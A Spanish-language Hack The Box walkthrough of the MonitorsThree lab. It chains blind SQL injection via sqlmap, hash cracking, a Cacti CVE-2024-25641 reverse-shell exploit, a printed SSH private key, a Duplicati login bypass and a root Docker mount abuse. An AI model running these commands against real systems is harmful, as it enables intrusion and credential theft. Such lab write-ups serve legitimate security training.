___
Tags: #HTB #Blind-SQLi #sqlmap #Cacti #CVE-2024-25641 #Port-Forwarding
___
# MonitorsThree

## Información General

**- Dificultad:** Medium <br>
**- Sistema operativo:**  Linux <br>
**- Fecha de resolución:** 23/11/2026 <br>
**- Enlace:** [MonitorsThree](https://app.hackthebox.com/machines/MonitorsThree) <br>

## Listado de Vulnerabilidades Identificadas

- **Inyección SQL ciega basada en tiempo (Time-Based Blind SQLi)** en el parámetro `username` (`POST /forgot_password.php`), permitiendo enumerar bases de datos (`monitorsthree_db`), tablas y registros de usuarios junto con sus hashes MD5 (obteniéndose las credenciales de `admin`).
    
- **Uso de algoritmo hash débil y contraseña débil (MD5 / contraseña predecible)** en la tabla `users` de `monitorsthree_db`, permitiendo recuperar en texto plano la contraseña del administrador (`greencacti2001`).
    
- **Ejecución remota de código (RCE) autenticada en Cacti 1.2.26 (CVE-2024-25641)** mediante la importación de paquetes XML/GZIP maliciosos firmados al vuelo en `package_import.php`, logrando acceso inicial como `www-data`.
    
- **Exposición de credenciales de base de datos y contraseña débil (bcrypt)** en `/var/www/html/cacti/include/config.php` (`cactiuser:cactiuser`), permitiendo consultar la tabla `user_auth` de Cacti y crackear con `rockyou.txt` la contraseña del usuario `marcus` (`12345678910`) para escalar privilegios a `marcus`.
    
- **Exposición de servicio interno y bypass de autenticación en Duplicati (puerto `127.0.0.1:8200`)** mediante túnel SSH con la clave privada de `marcus` y extracción de `server-passphrase` y `server-passphrase-salt` desde `/opt/duplicati/config/Duplicati-server.sqlite` para calcular el hash de sesión y acceder al panel.
    
- **Configuración insegura de contenedor Docker con privilegios de root y montaje del sistema de archivos anfitrión** (`PUID=0`, `PGID=0` y `- /:/source` en `/opt/duplicati/docker-compose.yml`), permitiendo crear y restaurar copias de seguridad sobre rutas del host como `root` y acceder a archivos restringidos como `/root/root.txt`.

## Reconocimiento

**HTB** nos proporciona la ip de la máquina objetivo **10.129.231.115**

### Ping

Dependiendo del resultado podemos deducir si es una máquina linux o window, por ejemplo:

```
ping -c 1 10.129.231.115
```

<p align="center">
<img src="images/MonitorsThree ping.png" width="600" alt="Resultado de Nmap">
</p>

**Su ttl es 63. Por tanto, es Linux**

## Enumeración

### Escaneo de puertos abiertos

#### Escaneo de puerto TCP

El comando que uso con nmap es:

```
sudo nmap -p- --open -sS -sC -sV --min-rate 2000 -n -Pn 10.129.231.115
```

<p align="center">
<img src="images/MonitorsThree nmap.png" width="600" alt="Resultado de Nmap">
</p>

| Open port | Service | Version                                                       |
| --------- | ------- | ------------------------------------------------------------- |
| 22        | ssh     | OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0) |
| 80        | http    | nginx 1.18.0 (Ubuntu)                                         |

### Website - 80

Para visualizar la pagina tendremos que registrar este dominio **monitorsthree.htb** en el fichero `/etc/hosts`

Se visita la url `http://monitorsthree.htb` en un navegador, donde podemos ver una simple página web:

<p align="center">
<img src="images/MonitorsThree web.png" width="600" alt="Resultado de Nmap">
</p>

Se puede observar un botón de `Login` en la parte superior derecha de esta página. Clickeando en éste redirige a `http://monitorsthree.htb/login.php`. De donde tenemos un simple panel de login:

<p align="center">
<img src="images/MonitorsThree loginphp.png" width="600" alt="Resultado de Nmap">
</p>

Esta página no nos permite crear un usuario. Sólo provee la opción de `Forgot password?`, la cual redirige a la ruta `/forgot_password.php`; que a su vez pregunta por un usuario para resetear su contraseña.

<p align="center">
<img src="images/MonitorsThree forgotpassword.png" width="600" alt="Resultado de Nmap">
</p>

Dado que no tenemos potenciales usuarios todavía, puede que volvamos a este portal más tarde.

Empezamos entonces a buscar por subdominios los cuales puedan estar aplicando `Vhost`. Para ello utilizamos la herramienta `ffuf`:

#### Fuzzing web

Se lleva acabo el siguiente comando para conseguir el siguiente subdominio **cacti.monitorsthree.htb** para poder visualizarlo se registrará en el fichero `/etc/hosts`

```
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ -u http://monitorsthree.htb/ -H 'Host: FUZZ.monitorsthree.htb' -fw 3598
```

<p align="center">
<img src="images/MonitorsThree cactis.png" width="600" alt="Resultado de Nmap">
</p>

Una vez agregado, visitamos `http://cacti.monitorsthree.htb`. Podemos ver un nuevo panel de login:

<p align="center">
<img src="images/MonitorsThree cactis-1.png" width="600" alt="Resultado de Nmap">
</p>

Sin credenciales poco podemos hacer aquí.

#### ¿Que es cacti?

**Cacti** es una plataforma web de código abierto diseñada para la monitorización de redes y sistemas que recolecta métricas de rendimiento (como uso de CPU, memoria o tráfico de red) mediante protocolos como SNMP o scripts personalizados, almacenando esos datos en bases de datos RRDtool para generar gráficas visuales en tiempo real.

#### ¿Es vulnerable la versión 1.2.26 de cacti?

Sí, **Cacti 1.2.26** es vulnerable, su **CVE** es **2024-25641**, es una vulnerabilidad de **ejecución remota de código (RCE) autenticada** que permite a un usuario con sesión iniciada y permisos para importar paquetes/plantillas (por ejemplo, mediante la funcionalidad de _Import Packages_ o _Import Templates_) abusar de una escritura arbitraria de archivos al procesar un paquete XML malicioso con firma manipulada, logrando escribir y ejecutar código PHP arbitrario en el servidor web.

## Shell como www-data

Investigando la pagina web principal de la siguiente url `http://monitorsthree.htb/forgot_password.php` cuando introduzco **empe'** como nombre de usuario para la recuperación de contraseña, me devuelve el siguiente error, eso significa que tenemos presente una inyección SQL.

<p align="center">
<img src="images/MonitorsThree sqli.png" width="600" alt="Resultado de Nmap">
</p>

### SQLI Blind

A continuación, usaremos la herramienta **sqlmap** para llevar acabo este ataque. Al iniciar la herramienta, se hacen dos preguntas:

```
got a 302 redirect to 'http://monitorsthree.htb/forgot_password.php'. Do you want to follow? [Y/n]

redirect is a result of a POST request. Do you want to resend original POST data to a new location? [Y/n]
```

Necesito que el primero sea Y, pero el segundo sea N. Si el segundo es Y, entonces envía la misma solicitud POST de vuelta a `/forgot_password.php` , que simplemente devuelve otra respuesta 302 sin posibilidad de evaluar la respuesta.

```
sqlmap -r req.txt --dbs
```

Se toma una petición HTTP guardada en `req.txt` para detectar las inyecciones SQL y enumera las bases de datos disponibles en el servidor objetivo. En la salida, `sqlmap` recupera de su sesión un punto de inyección SQL ciega basada en tiempo (`time-based blind`) en el parámetro POST `username` sobre MySQL, inyectando condiciones con `SLEEP` para inferir datos a partir del retraso de respuesta, y finalmente muestra las dos bases de datos encontradas: `information_schema` (de metadatos del sistema) y `monitorsthree_db` (la base de datos de la aplicación).

<p align="center">
<img src="images/MonitorsThree grr.png" width="600" alt="Resultado de Nmap">
<img src="images/MonitorsThree gr.png" width="600" alt="Resultado de Nmap">
</p>

```
sqlmap -r req.txt -D monitorsthree_db --tables
```

Se reutiliza la petición HTTP guardada en `req.txt` (aprovechando la inyección SQL ya detectada en la sesión anterior) y le indica a `sqlmap` con `-D monitorsthree_db` y `--tables` que enumere todas las tablas dentro de esa base de datos específica. En la respuesta, la herramienta extrae las 6 tablas existentes en `monitorsthree_db` —`changelog`, `customers`, `invoice_tasks`, `invoices`, `tasks` y `users`— y las presenta en formato de tabla ASCII, revelando información de negocio y de gestión de usuarios (como `users`, `customers` e `invoices`) que sirve como paso previo para consultar columnas o extraer registros.

<p align="center">
<img src="images/MonitorsThree jeje.png" width="600" alt="Resultado de Nmap">
</p>

```
sqlmap -r req.txt -D monitorsthree_db -T users --dump
```

Se toma la petición guardada en `req.txt` (reutilizando la inyección SQL de la sesión), selecciona la base de datos `monitorsthree_db` (`-D`) y la tabla `users` (`-T`), y con `--dump` extrae todos los registros y columnas de esa tabla. En la respuesta se muestran cuatro cuentas (`admin`, `mwatson`, `janderson` y `dthompson`) con sus correos `@monitorsthree.htb`, nombres, cargos/roles (`Super User`, `Website Administrator`, `Network Engineer`, `Database Manager`), fechas, salarios y contraseñas almacenadas como hashes MD5 de 32 caracteres hexadecimales (como `31a181c8372e3afc59dab863430610e8` para `admin`), que se resumen arriba en formato `email | hash | username` y abajo en la tabla completa. PD: Tarda bastante tiempo en dar la tabla.

```
admin@monitorsthree.htb | 31a181c8372e3afc59dab863430610e8 | admin 
mwatson@monitorsthree.htb | c585d01f2eb3e6e1073e92023088a3dd | mwatson  
janderson@monitorsthree.htb | 1e68b6eb86b45f6d92f8f292428f77ac | janderson 
dthompson@monitorsthree.htb | 633b683cc128fe244b00f176c8a950f5 | dthompson
```

<p align="center">
<img src="images/MonitorsThree tabla.png" width="600" alt="Resultado de Nmap">
</p>

### CrackStation

Se usara la herramienta [CrackStation](https://crackstation.net/) para conseguir la contraseña en texto plano:

<p align="center">
<img src="images/MonitorsThree passs.png" width="600" alt="Resultado de Nmap">
</p>

Por tanto, la nueva credencial conseguida es **admin**:**greencacti2001**

### Página principal

Estas credenciales permiten acceder a la página principal en `monitorsthree.htb` , lo que proporciona un panel de control. Hay varias páginas con múltiples tablas filtrables de tareas, facturas, usuarios, etc. Todo es muy estático, y no hay nada que requiera la entrada del usuario.

<p align="center">
<img src="images/MonitorsThree principal.png" width="600" alt="Resultado de Nmap">
</p>

### Subdominio Cacti

Su usa las mismas credenciales que sirven para acceder a `cacti.monitorsthree.htb` :

<p align="center">
<img src="images/MonitorsThree cacti.png" width="600" alt="Resultado de Nmap">
</p>

Incluso como usuario administrador, el panel de administración no ofrece muchas funciones interesantes.

### Exploit Cacti

La búsqueda de vulnerabilidades en esta versión de Cacti devuelve una serie de referencias a CVE-2024-25642, para llevar acabo la explotación el script se encuentra [aquí](https://www.exploit-db.com/exploits/52225)

#### Explicación del script

Este script es un _exploit_ autenticado en Python para **Cacti 1.2.26** (**CVE-2024-25641**) que logra ejecución remota de código (**RCE**) y abre una _reverse shell_ hacia la IP y el puerto que indiques (`--lhost` y `--lport`). Su funcionamiento aprovecha cómo `package_import.php` procesa paquetes importados (un XML comprimido en GZIP): el script inicia sesión obteniendo previamente el token `__csrf_magic`, genera un par de claves RSA de 2048 bits al vuelo para firmar tanto el payload PHP de _reverse shell_ como el XML que lo empaqueta en `resource/<aleatorio>.php`, sube primero el `.gz` en modo vista previa (`preview_only=on`) para obtener el ID del archivo en el HTML resultante, envía una segunda petición para confirmar la importación y escribir el archivo en el servidor, borra el `.gz` local y finalmente dispara la _shell_ haciendo un `GET` a `/resource/<aleatorio>.php` mientras tú escuchas con Netcat.

#### POC

Para ejecutar el _exploit_ de **CVE-2024-25641** (Cacti 1.2.26 Authenticated RCE), primero se pone a escuchar mi _listener_ (por ejemplo, `nc -lvnp 4445`) y luego ejecuta el script pasando los parámetros requeridos:

```
python3 52225.py --url http://cacti.monitorsthree.htb/cacti/ --user admin --password greencacti2001 --lhost 10.10.14.157 --lport 4445
```

<p align="center">
<img src="images/MonitorsThree ojito.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como Marcus

### Enumeración

Par mejorar la **shell** se usará este comando `python3 -c "import pty;pty.spawn('/bin/bash')"`
Por otro lado, en **/home** nos encontramos la carpeta **marcus**. Por tanto, intuyo que el siguiente paso es pasar de **www-data** a **marcus**.

Me situó en la siguiente ruta `/var/www/html/cacti` y desde intento buscar un archivo de configuración con el siguiente comando `find . -name "config*" 2>/dev/null`

<p align="center">
<img src="images/MonitorsThree ojito con catis.png" width="600" alt="Resultado de Nmap">
</p>

Obtenemos credenciales en **config.php** para una base de datos `MySQL`: `cactiuser:cactiuser`.

<p align="center">
<img src="images/MonitorsThree cactiuser.png" width="600" alt="Resultado de Nmap">
</p>

Podemos revisar si `MySQL` está corriendo en el puerto `3306` (el puerto por defecto de `MySQL`; además de estar especificado en el archivo `config.php` encontrado):

```
ss -nltp | grep 3306
```

<p align="center">
<img src="images/MonitorsThree 3306.png" width="600" alt="Resultado de Nmap">
</p>

### Mysql

Con este comando iniciamos la bbdd

```
mysql -u cactiuser -pcactiuser
```

Con este otro mostramos la bbdd disponible

```
show databases;
```

<p align="center">
<img src="images/MonitorsThree bbdd.png" width="600" alt="Resultado de Nmap">
</p>

Este comando selecciona la bbdd que queremos usar

```
use cacti;
```

<p align="center">
<img src="images/MonitorsThree use cacti.png" width="600" alt="Resultado de Nmap">
</p>

Nos muestra un motón de tablas pero la que nos interesa es **user_auth**

```
show tables;
```

<p align="center">
<img src="images/MonitorsThree tables shwod.png" width="600" alt="Resultado de Nmap">
</p>

Con este comando nos dará una tabla con los datos bien ordenados:

```
SELECT id, username, password, full_name, email_address, enabled FROM user_auth;
```

```
admin | $2y$10$tjPSsSP6UovL3OTNeam4Oe24TSRuSRRApmqf5vPinSer3mDuyG90G 
guest | $2y$10$SO8woUvjSFMr1CDo8O3cz.S6uJoqLaTe6/mvIcUuXzKsATo77nLHu 
marcus | $2y$10$Fq8wGXvlM3Le.5LIzmM9weFs9s6W2i1FLg3yrdNGmkIaxo79IBjtK
```

<p align="center">
<img src="images/MonitorsThree tables sdadasd.png" width="600" alt="Resultado de Nmap">
</p>

### John

Usaremos **john** para desecriptar el hash del usuario **marcus** 

```
john --wordlist=/usr/share/wordlists/rockyou.txt hsh.txt
```

<p align="center">
<img src="images/MonitorsThree cpass marchu.png" width="600" alt="Resultado de Nmap">
</p>

### Shell

```
su - marcus

id
```

<p align="center">
<img src="images/MonitorsThree marcusasdsasd.png" width="600" alt="Resultado de Nmap">
</p>

Obtención la flag de marcus

<p align="center">
<img src="images/MonitorsThree marcusflagasdas.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como root

### PortForwarding

Se revisa los puertos internos abiertos de la máquina víctima:

```
ss -nltp
```

El puerto `8200` es nuevo.

<p align="center">
<img src="images/MonitorsThree 82000.png" width="600" alt="Resultado de Nmap">
</p>

Una manera de saber si es un servicio web interno es usando `curl` contra el `localhost` y el puerto en cuestión:

```
curl -s -L http://127.0.0.1:8200 | head
```

Se obtiene un sitio web.

<p align="center">
<img src="images/MonitorsThree curl asdhjasd.png" width="600" alt="Resultado de Nmap">
</p>

Para visualizar la pagina web se tendra que llevar acabo esta web a nuestra kali, para ello necesito el **id_rsa** de este usuario que justamente se obtiene en esta ruta `/home/marcus/.ssh`

```
-----BEGIN OPENSSH PRIVATE KEY-----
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
-----END OPENSSH PRIVATE KEY-----
```

Se guarda como **id_rsa** y le damos el siguiente permiso `chmod 600 id_rsa`. Para traernos la pagina web a nuestra kali se usará el siguiente comando:

```
ssh -i id_rsa -L 8200:127.0.0.1:8200 marcus@monitorsthree.htb
```

<p align="center">
<img src="images/MonitorsThree kali.png" width="600" alt="Resultado de Nmap">
</p>

Nos vamos al navegador `http://127.0.0.1:8200/login.html` podemos visualizar el contenido:

<p align="center">
<img src="images/MonitorsThree duplicati.png" width="600" alt="Resultado de Nmap">
</p>

### Enumeración Duplicati

Duplicati es un sistema de "respaldo con cero confianza y totalmente encriptado". Intentaré una contraseña, pero falla:

<p align="center">
<img src="images/MonitorsThree falla.png" width="600" alt="Resultado de Nmap">
</p>

Se descubre que necesito encontrar una contraseña para acceder a la aplicación. Tras investigar, descubro que en realidad no necesito una contraseña, sino que puedo utilizar los datos de la configuración de Duplicati para evitar el proceso de inicio de sesión. Los pasos para hacerlo están detalladamente descritos en el artículo del [blog de Medium](https://read.martiandefense.org/duplicati-bypassing-login-authentication-with-server-passphrase-024d6991e9ee)

Para lograr esto, primero necesito obtener el " `Duplicati-server.sqlite` ", donde encontraré el " `server-passphrase` ", que necesito para eludir el inicio de sesión.

```
scp -i id_rsa marcus@monitorsthree.htb:/opt/duplicati/config/Duplicati-server.sqlite .
```

<p align="center">
<img src="images/MonitorsThree duplicate sqli.png" width="600" alt="Resultado de Nmap">
</p>

### Explotación Duplicati

Una vez que transferí la base de datos SQLite a mi máquina, utilicé la línea de comandos para ver la tabla relevante.

```
sqlite3 Duplicati-server.sqlite

select * from option;
```

<p align="center">
<img src="images/MonitorsThree  salñltadsd.png" width="600" alt="Resultado de Nmap">
</p>

Para calcular la contraseña correcta, se debe preparar el " `server-passphrase` " de la base de datos, convirtiéndolo de base64 y luego codificándolo en hexadecimal.

```
echo -n "Wb6e855L3sN9LTaCuwPXuautswTIQbekmMAr7BrK2Ho=" | base64 -d | xxd -p
```

<p align="center">
<img src="images/MonitorsThree numerosdada.png" width="600" alt="Resultado de Nmap">
</p>

El siguiente paso consiste en utilizar Burp para interceptar una solicitud de inicio de sesión con una contraseña arbitraria. Una vez que la he interceptado, también debo interceptar la respuesta a esta solicitud. Esto se puede hacer haciendo clic en **Do Intercept** - **Response to this request** Luego le damos a **Forward**

<p align="center">
<img src="images/MonitorsThree do intercept.png" width="600" alt="Resultado de Nmap">
</p>

En esta respuesta, obtendré el valor de "Nonce" y el valor ya conocido de "Salt" (que es el mismo valor que el " `server-passphrase-salt` " de la base de datos SQLite).

<p align="center">
<img src="images/MonitorsThree nonceee.png" width="600" alt="Resultado de Nmap">
</p>

Ahora, tomo el fragmento de código JavaScript del blog de Medium e introduzco el valor de "nonce" y la frase secrecía convertida.

```javascript
var noncedpwd = CryptoJS.SHA256(CryptoJS.enc.Hex.parse(CryptoJS.enc.Base64.parse('jD4J0kld4dGQDzhtUxAv6y4Lok7vWEVl7o8V/jDcmAw=') + '59be9ef39e4bdec37d2d3682bb03d7b9abadb304c841b7a498c02bec1acad87a')).toString(CryptoJS.enc.Base64);
```

Después de escribir " `allow pasting` " en la consola de desarrollo web, puedo pegar el fragmento de código JavaScript, ejecutarlo y mostrar el valor calculado.

<p align="center">
<img src="images/MonitorsThree consoleeee.png" width="600" alt="Resultado de Nmap">
</p>

Desde ahí, continúo enviando solicitudes hasta que intercepto una solicitud con el parámetro " `password` " en el cuerpo. El valor de este parámetro lo reemplazo con el valor recién calculado del JavaScript. De esta manera, he evitado el proceso de inicio de sesión en Duplicati.

<p align="center">
<img src="images/MonitorsThree passs-1.png" width="600" alt="Resultado de Nmap">
</p>

Se consigue atravesar el panel de login, y visualizamos el **index.html**

<p align="center">
<img src="images/MonitorsThree dlicati pasar password.png" width="600" alt="Resultado de Nmap">
</p>

### Copia de seguridad maliciosa

Al revisar los archivos asociados en `/opt` , noté que el contenedor de Docker se ejecutará como `root` , y que el sistema de archivos raíz del sistema anfitrión está completamente montado dentro del contenedor.

<p align="center">
<img src="images/MonitorsThree spurce docker.png" width="600" alt="Resultado de Nmap">
</p>

Desde ahí, puedo comenzar creando una nueva copia de seguridad a través de la interfaz web, o también puedo consultar la documentación y crear una copia de seguridad importando un archivo de configuración.

<p align="center">
<img src="images/MonitorsThree 1.png" width="600" alt="Resultado de Nmap">
</p>

Para hacerlo más fácil, no elijo cifrar mi copia de seguridad.

<p align="center">
<img src="images/MonitorsThree root.png" width="600" alt="Resultado de Nmap">
</p>

Se configura el destino para que esté fuera del contenedor, utilizando la ruta montada "`/source`". Se coloca la ruta de forma manual.

```
/source/tmp
```

<p align="center">
<img src="images/MonitorsThree tmppppppp.png" width="600" alt="Resultado de Nmap">
</p>

Como fuente de datos para mi copia de seguridad, selecciono nuevamente un archivo fuera del contenedor, a través del directorio `/source` . En este caso, quiero hacer una copia de seguridad de la flag de root. También configuro la copia de seguridad para que no se ejecute automáticamente, de modo que tenga un control total sobre cuándo se ejecuta exactamente esta copia de seguridad.

```
/source/root/root.txt
```

<p align="center">
<img src="images/MonitorsThree rooooottttxtad.png" width="600" alt="Resultado de Nmap">
</p>

En la siguiente pantalla, desmarcaré la opción "Ejecutar copias de seguridad automáticamente".

<p align="center">
<img src="images/MonitorsThree copaisasdasdas.png" width="600" alt="Resultado de Nmap">
</p>

Las opciones predeterminadas son adecuadas para la última pantalla.

<p align="center">
<img src="images/MonitorsThree brrasdsadas.png" width="600" alt="Resultado de Nmap">
</p>

Al pulsar "Guardar" (y posiblemente después de una actualización), aparece otra copia de seguridad en la pantalla principal. Al ampliar las opciones de copia de seguridad, haré clic en "Restaurar archivos...":

<p align="center">
<img src="images/MonitorsThree definitivo rasdas.png" width="600" alt="Resultado de Nmap">
</p>

Haga clic para agregar una nueva copia de seguridad y establezca la ruta de la carpeta en /source/tmp

<p align="center">
<img src="images/MonitorsThree restore.png" width="600" alt="Resultado de Nmap">
</p>

Selecciona esta ruta donde queremos que se guarde el **root.txt** `/source/home/marcus`

<p align="center">
<img src="images/MonitorsThree asdsdasdgdasdfasd.png" width="600" alt="Resultado de Nmap">
</p>

Por última, se obtendrá la flag de **root.txt**

<p align="center">
<img src="images/MonitorsThree flag root.png" width="600" alt="Resultado de Nmap">
</p>

## Conclusión

La máquina **Monitors Three** se compromete encadenando fallos de validación de entrada, gestión débil de credenciales y configuraciones inseguras de servicios: primero se explota una inyección SQL ciega en la recuperación de contraseña para extraer hashes MD5 y acceder como administrador tanto al panel principal como al subdominio de Cacti, donde se aprovecha **CVE-2024-25641** para obtener una shell como `www-data`; posteriormente, las credenciales de base de datos en `config.php` permiten crackear la contraseña débil de `marcus` (`12345678910`) y, mediante túnel SSH hacia Duplicati en el puerto `8200` y el cálculo del `noncedpwd` a partir de `Duplicati-server.sqlite`, se elude el login para abusar de un contenedor Docker ejecutado como root con el raíz del host montado en `/source` y leer `root.txt`.